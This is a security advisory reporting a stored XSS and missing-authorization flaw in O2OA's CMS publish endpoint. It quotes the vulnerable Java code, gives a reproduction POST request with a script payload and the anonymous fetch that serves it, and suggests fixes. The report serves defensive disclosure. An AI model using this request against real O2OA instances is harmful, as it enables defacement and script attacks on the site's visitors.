# O2OA: any authenticated user can publish arbitrary HTML/JS for any CMS document (stored XSS / defacement)

- Reporter: rockmelodies (rockysocket@gmail.com)
- Date: 2026-12-03
- Vendor: O2OA (o2oa/o2oa)
- Tested: O2OA 9.5.4 (official `o2oa/o2server:latest` image); source HEAD `8ef0c45` (v10.0), same code
- Class: CWE-79 Stored Cross-Site Scripting / CWE-862 Missing Authorization
- CVSS 3.1: 5.4 `AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N`

## 1. Summary

`POST /x_cms_assemble_control/jaxrs/document/{id}/publish/html` writes the caller-supplied `htmlContent` to `o2server/webServer/cms_publish/{id}.html`, which the front-end web server serves from the application's origin. The action loads the document by id only to check existence; it never checks whether the caller may read, edit or publish that document:

```java
// ActionPublishHtml.java:40-58
Document document = documentQueryService.get(id);        // existence only
if (document == null) throw new ExceptionEntityNotExist(id);
if (StringUtils.isBlank(wi.getHtmlContent())) throw new ExceptionFieldEmpty("htmlContent");
String htmlContent = URLDecoder.decode(wi.getHtmlContent(), "UTF-8");
this.dispatch(true, id + ".html", PUBLISH_PATH, htmlContent.getBytes(UTF_8));
```

Any authenticated account — including one that cannot read the document at all — can therefore replace the published page of any document id with attacker HTML, and the result is served anonymously (`/cms_publish/{id}.html`, HTTP 200).

## 2. Reproduction (real instance, 9.5.4)

`pocuser` has `permission/read=false` on victim's document `d5263a89-...` and gets `权限不足` from `/view` (same setup as the companion IDOR report).

```
# pocuser publishes HTML with script for a document it cannot read
POST /x_cms_assemble_control/jaxrs/document/d5263a89-.../publish/html
{"htmlContent":"<html><body><h1>PWNED-BY-POCUSER</h1><script>alert(document.domain)</script></body></html>"}
=> {"type":"success","data":{"value":true}}

# anonymous request, no session cookie
GET http://127.0.0.1:18080/cms_publish/d5263a89-afba-4865-94f3-1293b78c9948.html
=> HTTP/1.1 200
   <html><body><h1>PWNED-BY-POCUSER</h1><script>alert(document.domain)</script></body></html>
```

Figure 6 (runtime) shows the write and the anonymous fetch.

## 3. Impact

- Stored XSS on the O2OA origin: the page is served by the platform's own web server, so script runs with the site's origin, can perform authenticated actions on behalf of a visiting user (CSRF-style) and can render phishing content under the trusted domain.
- Defacement: the legitimate published page of any document can be overwritten by anyone with an account, without any permission on that document.

Precondition: an authenticated account and a document id (ids appear in URLs, lists, notifications and logs).

## 4. Suggested fix

1. Require publisher/manager rights (or at least `isDocumentReader`) on the target document before accepting the HTML.
2. Do not store caller HTML unmodified: sanitize/normalize, or render server-side from the form data.
3. Serve `/cms_publish/*` with `Content-Security-Policy` and `X-Content-Type-Options`, and consider a separate origin.

## 5. Disclosure

Vendor notified through the o2oa/o2oa issue tracker (no SECURITY.md, private reporting disabled). VulDB entry filed for CVE assignment. Reproduction on the official Docker image; transcript attached.